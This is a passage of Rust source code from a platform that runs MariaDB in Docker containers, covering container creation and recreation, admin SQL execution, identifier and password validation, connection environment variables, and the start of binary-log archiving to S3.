                        format!(
                            "Compressed MariaDB {} exceeds the {} byte limit",
                            label, max_compressed_bytes
                        ),
                    ));
                }
                sender.send(Ok(chunk)).await.map_err(|_| {
                    EngineError::engine_failure(
                        "MariaDB",
                        format!(
                            "MariaDB {} gzip decoder stopped before input completed",
                            label
                        ),
                    )
                })?;
            }
            if compressed_bytes == 0 {
                return Err(EngineError::engine_failure(
                    "MariaDB",
                    format!("Compressed MariaDB {} is empty", label),
                ));
            }
            Ok::<(), EngineError>(())
        }
        .await;
        drop(sender);

        let decoder_result = decoder.await.map_err(|error| {
            EngineError::engine_failure(
                "MariaDB",
                format!("MariaDB {} decompression task failed: {}", label, error),
            )
        })?;
        match (producer_result, decoder_result) {
            (_, Err(error)) => {
                let _ = tokio::fs::remove_file(output_path).await;
                Err(error)
            }
            (Err(error), Ok(_)) => {
                let _ = tokio::fs::remove_file(output_path).await;
                Err(error)
            }
            (Ok(()), Ok(written)) => Ok(written),
        }
    }

    async fn stream_body_to_file_bounded(
        mut body: aws_sdk_s3::primitives::ByteStream,
        output_path: &std::path::Path,
        label: &str,
        max_bytes: u64,
    ) -> Result<u64> {
        use tokio::io::AsyncWriteExt;

        let mut output = tokio::fs::File::create(output_path)
            .await
            .map_err(|error| {
                EngineError::engine_failure(
                    "MariaDB",
                    format!(
                        "Failed to create MariaDB {} staging file at {}: {}",
                        label,
                        output_path.display(),
                        error
                    ),
                )
            })?;
        let mut written = 0_u64;
        while let Some(chunk) = body.next().await {
            let chunk = chunk.map_err(|error| {
                EngineError::engine_failure(
                    "MariaDB",
                    format!("Failed to stream MariaDB {}: {}", label, error),
                )
            })?;
            written = written.checked_add(chunk.len() as u64).ok_or_else(|| {
                EngineError::engine_failure(
                    "MariaDB",
                    format!("MariaDB {} compressed size overflow", label),
                )
            })?;
            if written > max_bytes {
                drop(output);
                let _ = tokio::fs::remove_file(output_path).await;
                return Err(EngineError::engine_failure(
                    "MariaDB",
                    format!("MariaDB {} exceeds the {} byte limit", label, max_bytes),
                ));
            }
            output.write_all(&chunk).await.map_err(|error| {
                EngineError::engine_failure(
                    "MariaDB",
                    format!("Failed to write MariaDB {} staging file: {}", label, error),
                )
            })?;
        }
        output.flush().await.map_err(|error| {
            EngineError::engine_failure(
                "MariaDB",
                format!("Failed to flush MariaDB {} staging file: {}", label, error),
            )
        })?;
        if written == 0 {
            drop(output);
            let _ = tokio::fs::remove_file(output_path).await;
            return Err(EngineError::engine_failure(
                "MariaDB",
                format!("MariaDB {} is empty", label),
            ));
        }
        Ok(written)
    }

    fn get_effective_address_for_environment(
        &self,
        service_config: ServiceConfig,
        execution_environment: temps_core::ExecutionEnvironment,
    ) -> Result<(String, String)> {
        let config = self.get_mariadb_config(service_config)?;
        Ok(match execution_environment {
            temps_core::ExecutionEnvironment::Host => ("localhost".to_string(), config.port),
            temps_core::ExecutionEnvironment::Docker => (
                self.get_live_container_name(&config),
                MARIADB_INTERNAL_PORT.to_string(),
            ),
        })
    }

    fn get_mariadb_config(&self, service_config: ServiceConfig) -> Result<MariaDbConfig> {
        Self::parse_config(&self.name, &service_config)
    }

    /// The validated configuration of MariaDB service `name`, as this
    /// engine reads it from its stored parameters.
    pub fn parse_config(name: &str, service_config: &ServiceConfig) -> Result<MariaDbConfig> {
        let input_config: MariaDbInputConfig =
            serde_json::from_value(service_config.parameters.clone()).map_err(|e| {
                EngineError::invalid_input(
                    name,
                    format!("Failed to parse MariaDB configuration: {}", e),
                )
            })?;
        let config = MariaDbConfig::from(input_config);

        Self::validate_identifier("database", &config.database)?;
        Self::validate_identifier("username", &config.username)?;
        Self::validate_password("password", &config.password)?;
        Self::validate_password("root_password", &config.root_password)?;
        validate_mariadb_image(&config.docker_image).map_err(|reason| {
            EngineError::invalid_input(
                name,
                format!(
                    "Invalid MariaDB docker_image '{}': {}",
                    config.docker_image, reason
                ),
            )
        })?;

        Ok(config)
    }

    async fn create_container(
        &self,
        docker: &Docker,
        config: &MariaDbConfig,
        resource_limits: &ServiceResourceLimits,
    ) -> Result<()> {
        validate_mariadb_image(&config.docker_image).map_err(|reason| {
            EngineError::invalid_input(
                &self.name,
                format!(
                    "Refusing to execute MariaDB image '{}': {}",
                    config.docker_image, reason
                ),
            )
        })?;
        let container_name = self.get_container_name();

        if docker.inspect_image(&config.docker_image).await.is_ok() {
            info!(
                "MariaDB image {} already present locally",
                config.docker_image
            );
        } else {
            info!("Pulling MariaDB image {}", config.docker_image);
            tokio::time::timeout(
                MARIADB_IMAGE_PULL_TIMEOUT,
                crate::utils::pull_image_with_retry(docker, &config.docker_image, None),
            )
            .await
            .map_err(|_| {
                EngineError::failed(
                    &self.name,
                    format!(
                        "Timed out pulling MariaDB image {} after {}s",
                        config.docker_image,
                        MARIADB_IMAGE_PULL_TIMEOUT.as_secs()
                    ),
                )
            })?
            .map_err(|error| {
                EngineError::failed(
                    &self.name,
                    mariadb_image_pull_failure_message(&config.docker_image, &error.to_string()),
                )
            })?;
        }

        let containers = docker
            .list_containers(Some(bollard::query_parameters::ListContainersOptions {
                all: true,
                filters: Some(HashMap::from([(
                    "name".to_string(),
                    vec![super::exact_container_name_filter(&container_name)],
                )])),
                ..Default::default()
            }))
            .await?;

        if let Some(existing) = containers.first() {
            // The reference the container was created from; the list API
            // reports an image ID once the tag has moved to a newer digest.
            let existing_image = super::recreate_guard::created_image(docker, &container_name)
                .await
                .or_else(|| existing.image.clone())
                .unwrap_or_default();
            let same_image = existing_image == config.docker_image;
            // Same image: changed environment overrides and an edited host
            // port call for a new container. Never for an imported,
            // operator-owned one. An edited port is looked for with a new
            // image too: a recreate that left the original in place is that
            // port not applied (#2555 review).
            let port_drift = match &config.container_name {
                None => {
                    super::checked_host_port_drift(
                        docker,
                        &self.name,
                        &container_name,
                        &[(MARIADB_CONTAINER_PORT, &config.port)],
                    )
                    .await?
                }
                Some(_) => None,
            };
            let env_drift = match (same_image, &config.container_name) {
                (true, None) => {
                    crate::env_overrides::container_drift(
                        docker,
                        &container_name,
                        &config.env_overrides,
                    )
                    .await
                }
                _ => None,
            };
            if same_image {
                let Some(drift) = super::drift_reasons([env_drift, port_drift.clone()]) else {
                    info!(
                        "Container {} already exists with same image",
                        container_name
                    );
                    return Ok(());
                };
                if !super::may_replace_existing_container() {
                    return super::leave_as_found(
                        docker,
                        &self.name,
                        &container_name,
                        &drift,
                        &mariadb_desired_ports(config),
                        port_drift.as_deref(),
                    )
                    .await;
                }
                info!(
                    "Container {} has configuration drift ({}), recreating it",
                    container_name, drift
                );
            } else {
                if !super::may_replace_existing_container() {
                    return super::leave_as_found(
                        docker,
                        &self.name,
                        &container_name,
                        &format!("its image is {existing_image}, not {}", config.docker_image),
                        &mariadb_desired_ports(config),
                        None,
                    )
                    .await;
                }
                info!(
                    "Container {} already exists with different image (current: {}, requested: {}), recreating it",
                    container_name, existing_image, config.docker_image
                );
            }
            let result = super::recreate_guard::recreate_preserving_data(
                super::recreate_guard::RecreateRequest {
                    docker,
                    engine: super::recreate_guard::ManagedEngine::MariaDb,
                    service_name: &self.name,
                    container_name: &container_name,
                    replacement: self.replacement_storage(),
                    operation: if same_image {
                        "applying its current configuration"
                    } else {
                        "changing its image"
                    },
                },
                || self.create_fresh_container(docker, config, resource_limits),
            )
            .await
            .map(|_| ())
            .map_err(EngineError::from);
            // An edited port that was not applied is an error, never
            // success (#2454); overrides alone are reported by start().
            return if same_image {
                super::finish_drift_recreate(
                    docker,
                    result,
                    &self.name,
                    &container_name,
                    port_drift.as_deref(),
                    super::original_after_unapplied_port(),
                )
                .await
            } else {
                super::finish_image_recreate(
                    docker,
                    result,
                    &self.name,
                    &container_name,
                    port_drift.as_deref(),
                )
                .await
            };
        }

        self.create_fresh_container(docker, config, resource_limits)
            .await
    }

    /// The storage a container created by this service mounts, for
    /// [`recreate_guard`](super::recreate_guard).
    fn replacement_storage(&self) -> super::recreate_guard::ReplacementStorage {
        super::recreate_guard::ReplacementStorage {
            data_dir: "/var/lib/mysql".to_string(),
            mounts: vec![super::recreate_guard::PlannedMount {
                volume: format!("mariadb_data_{}", self.name),
                target: "/var/lib/mysql".to_string(),
            }],
        }
    }

    /// Create, start and wait for a new container. The caller has made sure
    /// no container with this name exists.
    async fn create_fresh_container(
        &self,
        docker: &Docker,
        config: &MariaDbConfig,
        resource_limits: &ServiceResourceLimits,
    ) -> Result<()> {
        let container_name = self.get_container_name();
        self.warn_if_host_capacity_tight(docker, config, resource_limits)
            .await;

        let service_label_key = format!("{}service_type", temps_core::DOCKER_LABEL_PREFIX);
        let name_label_key = format!("{}service_name", temps_core::DOCKER_LABEL_PREFIX);
        let container_labels = HashMap::from([
            (service_label_key, "mariadb".to_string()),
            (name_label_key, self.name.clone()),
            crate::env_overrides::container_label(&config.env_overrides),
        ]);

        let env_vars = mariadb_container_env(config);

        let volume_name = format!("mariadb_data_{}", self.name);
        docker
            .create_volume(bollard::models::VolumeCreateRequest {
                name: Some(volume_name.clone()),
                ..Default::default()
            })
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to create MariaDB volume: {}", e),
                )
            })?;

        let mut host_config = bollard::models::HostConfig {
            port_bindings: Some(crate::utils::local_port_binding(
                MARIADB_CONTAINER_PORT,
                &config.port,
            )),
            mounts: Some(vec![bollard::models::Mount {
                target: Some("/var/lib/mysql".to_string()),
                source: Some(volume_name),
                typ: Some(bollard::models::MountType::VOLUME),
                ..Default::default()
            }]),
            log_config: Some(crate::utils::default_service_log_config()),
            security_opt: Some(vec!["no-new-privileges:true".to_string()]),
            pids_limit: Some(512),
            init: crate::utils::MANAGED_SERVICE_CONTAINER_INIT,
            ..Default::default()
        };
        resource_limits.apply_to_host_config(&mut host_config);

        ensure_network_exists(docker).await.map_err(|e| {
            EngineError::failed(
                &self.name,
                format!("Failed to ensure network exists: {:?}", e),
            )
        })?;
        let networking_config = Some(bollard::models::NetworkingConfig {
            endpoints_config: Some(HashMap::from([(
                temps_core::NETWORK_NAME.to_string(),
                bollard::models::EndpointSettings {
                    ..Default::default()
                },
            )])),
        });

        let container_config = bollard::models::ContainerCreateBody {
            image: Some(config.docker_image.clone()),
            exposed_ports: Some(Vec::from(["3306/tcp".to_string()])),
            env: Some(env_vars),
            labels: Some(container_labels),
            // Tuning args + binary-logging args. Binlog is enabled by default
            // so the service is PITR-capable from creation (the MariaDB analog
            // of Postgres WAL archiving). Enabling binlog requires the flags at
            // server start, so existing containers created before this adopt it
            // on their next recreate (e.g. image upgrade); we do not force a
            // disruptive recreate of a healthy running container here.
            cmd: Some(mariadb_server_command(
                &self.name,
                config.size_profile,
                config.binlog_archive_interval,
            )),
            host_config: Some(bollard::models::HostConfig {
                restart_policy: Some(bollard::models::RestartPolicy {
                    name: Some(bollard::models::RestartPolicyNameEnum::ALWAYS),
                    maximum_retry_count: None,
                }),
                ..host_config
            }),
            networking_config,
            healthcheck: Some(
                temps_providers_core::healthcheck::managed_health_config(
                    docker,
                    temps_providers_core::externalsvc::recreate_guard::ManagedEngine::MariaDb,
                    &container_name,
                    crate::workload::DatabaseEngine::Mariadb
                        .healthcheck_script(&std::collections::BTreeMap::new()),
                )
                .await,
            ),
            ..Default::default()
        };

        // ADR-055 Phase 4: a database in `enforce` mode is created from its
        // admitted workload spec through the Docker driver; every other
        // database sends this request exactly as before.
        let container_id = match crate::workload::registry::enforced_create(
            docker,
            &container_name,
            &container_config,
        )
        .await
        {
            Some(created) => created.map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to create MariaDB container: {}", e),
                )
            })?,
            None => {
                docker
                    .create_container(
                        Some(
                            bollard::query_parameters::CreateContainerOptionsBuilder::new()
                                .name(&container_name)
                                .build(),
                        ),
                        container_config,
                    )
                    .await
                    .map_err(|e| {
                        EngineError::failed(
                            &self.name,
                            format!("Failed to create MariaDB container: {}", e),
                        )
                    })?
                    .id
            }
        };

        docker
            .start_container(
                &container_id,
                None::<bollard::query_parameters::StartContainerOptions>,
            )
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to start MariaDB container: {}", e),
                )
            })?;

        self.wait_for_container_health(docker, &container_id)
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to wait for MariaDB container health: {}", e),
                )
            })?;

        info!("MariaDB container {} created and started", container_id);
        Ok(())
    }

    async fn warn_if_host_capacity_tight(
        &self,
        docker: &Docker,
        config: &MariaDbConfig,
        resource_limits: &ServiceResourceLimits,
    ) {
        let Ok(containers) = docker
            .list_containers(Some(bollard::query_parameters::ListContainersOptions {
                all: true,
                ..Default::default()
            }))
            .await
        else {
            return;
        };

        let service_label_key = format!("{}service_type", temps_core::DOCKER_LABEL_PREFIX);
        let existing_mariadb_count = containers
            .iter()
            .filter(|container| {
                let labeled = container
                    .labels
                    .as_ref()
                    .and_then(|labels| labels.get(&service_label_key))
                    .map(|value| value == "mariadb")
                    .unwrap_or(false);
                let named = container.names.as_ref().is_some_and(|names| {
                    names
                        .iter()
                        .any(|name| name.trim_start_matches('/').starts_with("mariadb-"))
                });
                labeled || named
            })
            .count();

        let host_memory_mb = Self::host_memory_mb();
        let requested_memory_mb = resource_limits
            .memory_mb
            .unwrap_or(match config.size_profile {
                MariaDbSizeProfile::Small => 512,
                MariaDbSizeProfile::Standard => 1024,
                MariaDbSizeProfile::Dedicated => 0,
            });

        if let Some(host_memory_mb) = host_memory_mb {
            let projected = if requested_memory_mb > 0 {
                requested_memory_mb * (existing_mariadb_count as i64 + 1)
            } else {
                0
            };
            if host_memory_mb <= 8192 && existing_mariadb_count >= 1 {
                warn!(
                    service = %self.name,
                    profile = config.size_profile.as_str(),
                    existing_mariadb_services = existing_mariadb_count,
                    host_memory_mb,
                    projected_mariadb_limit_mb = projected,
                    "Creating another MariaDB service container on a small host. Prefer sharing one MariaDB service across projects; Temps links create separate per-project databases inside that service."
                );
            }
        } else if existing_mariadb_count >= 2 {
            warn!(
                service = %self.name,
                profile = config.size_profile.as_str(),
                existing_mariadb_services = existing_mariadb_count,
                "Creating another MariaDB service container. Prefer sharing one MariaDB service across projects; Temps links create separate per-project databases inside that service."
            );
        }
    }

    fn host_memory_mb() -> Option<i64> {
        let meminfo = std::fs::read_to_string("/proc/meminfo").ok()?;
        let total_kb = meminfo.lines().find_map(|line| {
            let rest = line.strip_prefix("MemTotal:")?;
            rest.split_whitespace().next()?.parse::<i64>().ok()
        })?;
        Some(total_kb / 1024)
    }

    async fn wait_for_container_health(&self, docker: &Docker, container_id: &str) -> Result<()> {
        let mut delay = Duration::from_millis(500);
        let mut total_wait = Duration::from_secs(0);
        let max_wait = Duration::from_secs(120);
        let max_delay = Duration::from_secs(2);

        while total_wait < max_wait {
            let info = docker
                .inspect_container(container_id, None::<InspectContainerOptions>)
                .await?;
            if let Some(state) = info.state {
                let is_running =
                    state.status == Some(bollard::models::ContainerStateStatusEnum::RUNNING);
                let health_status = state.health.as_ref().and_then(|h| h.status.as_ref());

                if is_running
                    && (health_status.is_none()
                        || health_status == Some(&bollard::models::HealthStatusEnum::HEALTHY))
                {
                    return Ok(());
                }

                if state.status == Some(bollard::models::ContainerStateStatusEnum::EXITED)
                    || state.status == Some(bollard::models::ContainerStateStatusEnum::DEAD)
                {
                    let exit_code = state.exit_code.unwrap_or(-1);
                    return Err(EngineError::failed(
                        &self.name,
                        format!(
                            "MariaDB container exited unexpectedly with code {}",
                            exit_code
                        ),
                    ));
                }
            }

            sleep(delay).await;
            total_wait += delay;
            delay = std::cmp::min(delay.mul_f32(1.5), max_delay);
        }

        Err(EngineError::failed(
            &self.name,
            "MariaDB container health check timed out",
        ))
    }

    async fn run_container_command(
        &self,
        container_name: &str,
        cmd: Vec<String>,
        env: Option<Vec<String>>,
        timeout: Duration,
    ) -> Result<String> {
        tokio::time::timeout(timeout, async {
            let output = temps_docker_util::exec_capture(
                &self.docker,
                container_name,
                bollard::exec::CreateExecOptions {
                    cmd: Some(cmd),
                    env,
                    attach_stdout: Some(true),
                    attach_stderr: Some(true),
                    ..Default::default()
                },
                temps_docker_util::ExecCaptureOptions::combined(
                    temps_docker_util::OutputLimit::Unbounded,
                ),
            )
            .await
            .map_err(|error| {
                use temps_docker_util::DockerUtilError;
                let stage = match &error {
                    DockerUtilError::ExecCreate { .. } => "create MariaDB exec",
                    DockerUtilError::ExecStart { .. } => "start MariaDB exec",
                    DockerUtilError::ExecStream { .. } => "read MariaDB exec output",
                    _ => "inspect MariaDB exec",
                };
                EngineError::failed(
                    &self.name,
                    format!("Failed to {}: {}", stage, error.cause_text()),
                )
            })?;
            let output_text = output.stdout;
            let exit_code = output.exit_code.unwrap_or(-1);
            if exit_code != 0 {
                return Err(EngineError::failed(
                    &self.name,
                    format!(
                        "MariaDB command failed with exit code {}: {}",
                        exit_code,
                        output_text.trim()
                    ),
                ));
            }

            Ok(output_text)
        })
        .await
        .map_err(|_| {
            EngineError::failed(
                &self.name,
                format!("MariaDB command timed out after {}s", timeout.as_secs()),
            )
        })?
    }

    async fn run_admin_sql(&self, config: &MariaDbConfig, sql: &str) -> Result<()> {
        let container_name = self.get_live_container_name(config);
        self.run_container_command(
            &container_name,
            vec![
                "sh".to_string(),
                "-c".to_string(),
                "if command -v mariadb >/dev/null 2>&1; then \
                     mariadb -uroot -e \"$TEMPS_MARIADB_SQL\"; \
                 else \
                     mysql -uroot -e \"$TEMPS_MARIADB_SQL\"; \
                 fi"
                .to_string(),
            ],
            Some(vec![
                format!("MYSQL_PWD={}", config.root_password),
                format!("MARIADB_PWD={}", config.root_password),
                format!("TEMPS_MARIADB_SQL={}", sql),
            ]),
            Duration::from_secs(15),
        )
        .await
        .map(|_| ())
    }

    async fn ping(&self, config: &MariaDbConfig) -> Result<()> {
        let container_name = self.get_live_container_name(config);
        self.run_container_command(
            &container_name,
            vec![
                "sh".to_string(),
                "-c".to_string(),
                "if command -v mariadb-admin >/dev/null 2>&1; then \
                     mariadb-admin ping -h 127.0.0.1 -uroot --silent; \
                 else \
                     mysqladmin ping -h 127.0.0.1 -uroot --silent; \
                 fi"
                .to_string(),
            ],
            Some(vec![
                format!("MYSQL_PWD={}", config.root_password),
                format!("MARIADB_PWD={}", config.root_password),
            ]),
            Duration::from_secs(5),
        )
        .await
        .map(|_| ())
    }

    /// Run one query as root and return its rows as tab-separated text
    /// without a header (`-N -B`).
    async fn run_admin_query(&self, config: &MariaDbConfig, sql: &str) -> Result<String> {
        let container_name = self.get_live_container_name(config);
        self.run_container_command(
            &container_name,
            vec![
                "sh".to_string(),
                "-c".to_string(),
                "if command -v mariadb >/dev/null 2>&1; then \
                     mariadb -uroot -N -B -e \"$TEMPS_MARIADB_SQL\"; \
                 else \
                     mysql -uroot -N -B -e \"$TEMPS_MARIADB_SQL\"; \
                 fi"
                .to_string(),
            ],
            Some(vec![
                format!("MYSQL_PWD={}", config.root_password),
                format!("MARIADB_PWD={}", config.root_password),
                format!("TEMPS_MARIADB_SQL={}", sql),
            ]),
            Duration::from_secs(15),
        )
        .await
    }

    /// Refuse to give a deployment a sandbox's database: a name in the
    /// sandbox namespace, or one the sandbox user its name would have exists
    /// for (a sandbox database from before the namespace, such as
    /// `<project>_sandbox` for an environment slugged `sandbox`). Only root
    /// can create or drop that user, so the sandbox cannot hide it.
    async fn check_not_a_sandbox_database(
        &self,
        config: &MariaDbConfig,
        database: &str,
    ) -> Result<()> {
        if temps_providers_core::sandbox_namespace::is_reserved_sandbox_database_name(database) {
            return temps_providers_core::sandbox_namespace::check_deployment_database(
                "MariaDB", database, None,
            )
            .map_err(EngineError::from);
        }
        let user = temps_providers_core::sandbox_namespace::sandbox_role_name(database);
        let output = self
            .run_admin_query(
                config,
                &sandbox_user_count_query(&Self::sql_string_literal(&user)),
            )
            .await?;
        let count: u64 = output.trim().parse().map_err(|error| {
            EngineError::failed(
                &self.name,
                format!(
                    "Failed to read whether a sandbox user exists for MariaDB database '{}' \
                 (output '{}'): {}",
                    database,
                    output.trim(),
                    error
                ),
            )
        })?;
        let evidence = (count > 0).then(|| format!("the sandbox user '{user}'@'%' exists for it"));
        temps_providers_core::sandbox_namespace::check_deployment_database(
            "MariaDB", database, evidence,
        )
        .map_err(EngineError::from)
    }

    async fn create_database(&self, service_config: ServiceConfig, database: &str) -> Result<()> {
        Self::validate_identifier("database", database)?;
        let config = self.get_mariadb_config(service_config)?;
        self.check_not_a_sandbox_database(&config, database).await?;

        let database_ident = Self::quote_identifier(database);
        let username_literal = Self::sql_string_literal(&config.username);
        let password_literal = Self::sql_string_literal(&config.password);
        let sql = format!(
            "CREATE DATABASE IF NOT EXISTS {database_ident}; \
             CREATE USER IF NOT EXISTS {username_literal}@'%' IDENTIFIED BY {password_literal}; \
             GRANT ALL PRIVILEGES ON {database_ident}.* TO {username_literal}@'%'; \
             FLUSH PRIVILEGES;"
        );

        self.run_admin_sql(&config, &sql).await
    }

    async fn drop_database(&self, service_config: ServiceConfig, database: &str) -> Result<()> {
        Self::validate_identifier("database", database)?;
        let config = self.get_mariadb_config(service_config)?;
        let sql = format!(
            "DROP DATABASE IF EXISTS {};",
            Self::quote_identifier(database)
        );
        self.run_admin_sql(&config, &sql).await
    }

    fn build_runtime_env_vars(
        &self,
        service_config: ServiceConfig,
        resource_name: &str,
    ) -> Result<HashMap<String, String>> {
        let config = self.get_mariadb_config(service_config)?;
        Self::build_env_vars(
            &self.get_live_container_name(&config),
            MARIADB_INTERNAL_PORT,
            resource_name,
            &config.username,
            &config.password,
        )
    }

    pub fn build_env_vars(
        host: &str,
        port: &str,
        database: &str,
        username: &str,
        password: &str,
    ) -> Result<HashMap<String, String>> {
        Self::validate_identifier("database", database)?;
        Self::validate_identifier("username", username)?;
        Self::validate_password("password", password)?;

        let url = format!(
            "mysql://{}:{}@{}:{}/{}",
            urlencoding::encode(username),
            urlencoding::encode(password),
            host,
            port,
            database
        );

        let mut env_vars = HashMap::new();
        env_vars.insert("DATABASE_URL".to_string(), url.clone());
        env_vars.insert("MYSQL_URL".to_string(), url.clone());
        env_vars.insert("MYSQL_HOST".to_string(), host.to_string());
        env_vars.insert("MYSQL_PORT".to_string(), port.to_string());
        env_vars.insert("MYSQL_DATABASE".to_string(), database.to_string());
        env_vars.insert("MYSQL_USER".to_string(), username.to_string());
        env_vars.insert("MYSQL_PASSWORD".to_string(), password.to_string());
        env_vars.insert("MARIADB_URL".to_string(), url);
        env_vars.insert("MARIADB_HOST".to_string(), host.to_string());
        env_vars.insert("MARIADB_PORT".to_string(), port.to_string());
        env_vars.insert("MARIADB_DATABASE".to_string(), database.to_string());
        env_vars.insert("MARIADB_USER".to_string(), username.to_string());
        env_vars.insert("MARIADB_PASSWORD".to_string(), password.to_string());
        Ok(env_vars)
    }

    pub fn normalize_database_name(name: &str) -> String {
        let normalized = name
            .to_lowercase()
            .chars()
            .map(|c| if c.is_ascii_alphanumeric() { c } else { '_' })
            .collect::<String>();

        let prefixed = if normalized
            .chars()
            .next()
            .map(|c| c.is_ascii_digit())
            .unwrap_or(true)
        {
            format!("db_{}", normalized)
        } else {
            normalized
        };

        if prefixed.len() > 63 {
            prefixed[..63].to_string()
        } else {
            prefixed
        }
    }

    fn validate_identifier(label: &str, value: &str) -> Result<()> {
        if value.is_empty() {
            return Err(EngineError::invalid_value(
                "MariaDB",
                format!("{} cannot be empty", label),
            ));
        }
        if value.len() > 63 {
            return Err(EngineError::invalid_value(
                "MariaDB",
                format!("{} '{}' exceeds 63 character limit", label, value),
            ));
        }
        let mut chars = value.chars();
        let Some(first) = chars.next() else {
            return Err(EngineError::invalid_value(
                "MariaDB",
                format!("{} cannot be empty", label),
            ));
        };
        if !first.is_ascii_alphabetic() && first != '_' {
            return Err(EngineError::invalid_value(
                "MariaDB",
                format!(
                    "{} '{}' must start with a letter or underscore",
                    label, value
                ),
            ));
        }
        if !chars.all(|c| c.is_ascii_alphanumeric() || c == '_') {
            return Err(EngineError::invalid_value("MariaDB", format!("{} '{}' contains invalid characters. Only ASCII letters, digits, and underscores are allowed",
                label,
                value)));
        }
        Ok(())
    }

    fn validate_password(label: &str, value: &str) -> Result<()> {
        if value.len() < MIN_PASSWORD_LENGTH {
            return Err(EngineError::invalid_value(
                "MariaDB",
                format!(
                    "{} must be at least {} characters",
                    label, MIN_PASSWORD_LENGTH
                ),
            ));
        }
        if value.len() > 256 {
            return Err(EngineError::invalid_value(
                "MariaDB",
                format!("{} too long (max 256 characters)", label),
            ));
        }
        for (i, c) in value.chars().enumerate() {
            match c {
                '\'' => {
                    return Err(EngineError::invalid_value(
                        "MariaDB",
                        format!("{} contains a single quote at position {}", label, i),
                    ))
                }
                '\\' => {
                    return Err(EngineError::invalid_value(
                        "MariaDB",
                        format!("{} contains a backslash at position {}", label, i),
                    ))
                }
                '\0' => {
                    return Err(EngineError::invalid_value(
                        "MariaDB",
                        format!("{} contains a null byte", label),
                    ))
                }
                '\n' | '\r' => {
                    return Err(EngineError::invalid_value(
                        "MariaDB",
                        format!("{} contains a newline", label),
                    ))
                }
                c if c.is_control() => {
                    return Err(EngineError::invalid_value(
                        "MariaDB",
                        format!("{} contains control character at position {}", label, i),
                    ))
                }
                _ => {}
            }
        }
        Ok(())
    }

    fn quote_identifier(value: &str) -> String {
        format!("`{}`", value)
    }

    fn sql_string_literal(value: &str) -> String {
        format!("'{}'", value.replace('\\', "\\\\").replace('\'', "\\'"))
    }

    fn env_to_map(env: Option<Vec<String>>) -> HashMap<String, String> {
        env.unwrap_or_default()
            .into_iter()
            .filter_map(|entry| {
                let (key, value) = entry.split_once('=')?;
                Some((key.to_string(), value.to_string()))
            })
            .collect()
    }

    fn first_non_empty<'a>(values: impl IntoIterator<Item = Option<&'a String>>) -> Option<String> {
        values
            .into_iter()
            .flatten()
            .find(|value| !value.trim().is_empty())
            .cloned()
    }

    fn json_string(value: &serde_json::Value, key: &str) -> Option<String> {
        value
            .get(key)
            .and_then(|v| v.as_str())
            .filter(|s| !s.trim().is_empty())
            .map(ToString::to_string)
    }

    fn extract_host_port(container: &bollard::models::ContainerInspectResponse) -> Option<String> {
        container
            .network_settings
            .as_ref()
            .and_then(|settings| settings.ports.as_ref())
            .and_then(|ports| ports.get("3306/tcp"))
            .and_then(|bindings| bindings.as_ref())
            .and_then(|bindings| bindings.first())
            .and_then(|binding| binding.host_port.clone())
    }

    async fn verify_import_connection(
        username: &str,
        password: &str,
        port: &str,
        database: &str,
    ) -> Result<()> {
        let connection_url = format!(
            "mysql://{}:{}@localhost:{}/{}",
            urlencoding::encode(username),
            urlencoding::encode(password),
            port,
            urlencoding::encode(database)
        );

        let pool = sqlx::mysql::MySqlPoolOptions::new()
            .max_connections(1)
            .connect(&connection_url)
            .await
            .map_err(|e| {
                EngineError::engine_failure("MariaDB", format!("Failed to connect to MariaDB-compatible container at localhost:{} with provided credentials: {}",
                    port,
                    e))
            })?;
        pool.close().await;
        Ok(())
    }

    fn backup_key_from_location(location: &str, bucket: &str) -> String {
        let bucket_prefix = format!("s3://{}/", bucket);
        location
            .strip_prefix(&bucket_prefix)
            .unwrap_or(location)
            .to_string()
    }

    // ── Binary-log archiver (PITR "frequent scheduled ship" half) ──────────
    //
    // MariaDB has no continuous archiver, so a background task periodically
    // ships closed binary-log segments to S3. The active (last) segment is
    // never shipped because it is still being written. A manifest object
    // records which segments have been shipped so the run is idempotent and
    // the restore path knows what is available to replay.

    /// Ship every closed (rotated) binary-log segment that has not yet been
    /// archived to S3, advancing the manifest only past segments that actually
    /// uploaded successfully. Returns the number of segments shipped this run;
    /// a segment that does not upload fails the run (after the manifest
    /// records the ones before it), so a failure never reads as up to date.
    ///
    /// Steps:
    /// 1. `FLUSH BINARY LOGS` rotates the active segment closed.
    /// 2. `SHOW BINARY LOGS` lists segments; the last one is still active.
    /// 3. The S3 manifest's `last_shipped_file` gates what is new.
    /// 4. Each newer closed segment is downloaded, gzipped, and PUT.
    /// 5. The manifest is rewritten to reflect what landed.
    ///
    /// Credentials are passed via `MYSQL_PWD`/`MARIADB_PWD` exec env, never on
    /// argv, and are never logged.
    pub async fn archive_binlogs(
        &self,
        s3_client: &aws_sdk_s3::Client,
        s3_source: &temps_entities::s3_sources::Model,
        config: &MariaDbConfig,
    ) -> Result<usize> {
        let container_name = self.get_live_container_name(config);
        let bucket = &s3_source.bucket_name;
        let prefix = s3_source.bucket_path.trim_matches('/');

        // 0. A server without binary logging has nothing to ship, and every
        //    statement below would fail on it with a bare SQL error. Said
        //    once, with why and what turns it on, before anything runs.
        if !self.binary_logging_enabled(config).await? {
            return Err(EngineError::Conflict {
                service: self.name.clone(),
                reason: binary_logging_off_reason(&container_name),
            });
        }

        // 1. Rotate so the currently-active segment closes and becomes
        //    shippable on this (or a subsequent) run.
        self.flush_binary_logs(config).await?;

        // 2. Enumerate segments. The last entry is the new active segment.
        let raw = self.show_binary_logs(config).await?;
        let all_files = Self::parse_show_binary_logs(&raw)?;
        let closed = Self::closed_binlog_files(&all_files);
        if closed.is_empty() {
            debug!(
                service = %self.name,
                "No closed MariaDB binlog segments to archive yet"
            );
            return Ok(0);
        }

        // 3. Read the manifest to learn what we have already shipped.
        let mut manifest = self
            .read_binlog_manifest(s3_client, bucket, prefix, &self.name)
            .await?;

        // 4. Compute the to-ship set: closed segments lexicographically
        //    greater than last_shipped_file (excludes the active file and
        //    anything already shipped).
        let to_ship = Self::binlogs_to_ship(&all_files, manifest.last_shipped_file.as_deref());
        if to_ship.is_empty() {
            debug!(service = %self.name, "MariaDB binlogs already up to date in S3");
            return Ok(0);
        }

        info!(
            service = %self.name,
            count = to_ship.len(),
            "Shipping MariaDB binlog segment(s) to S3"
        );

        let mut shipped = 0usize;
        // The segment that did not upload, and why: the run then fails
        // instead of reporting the segments it never shipped as up to date.
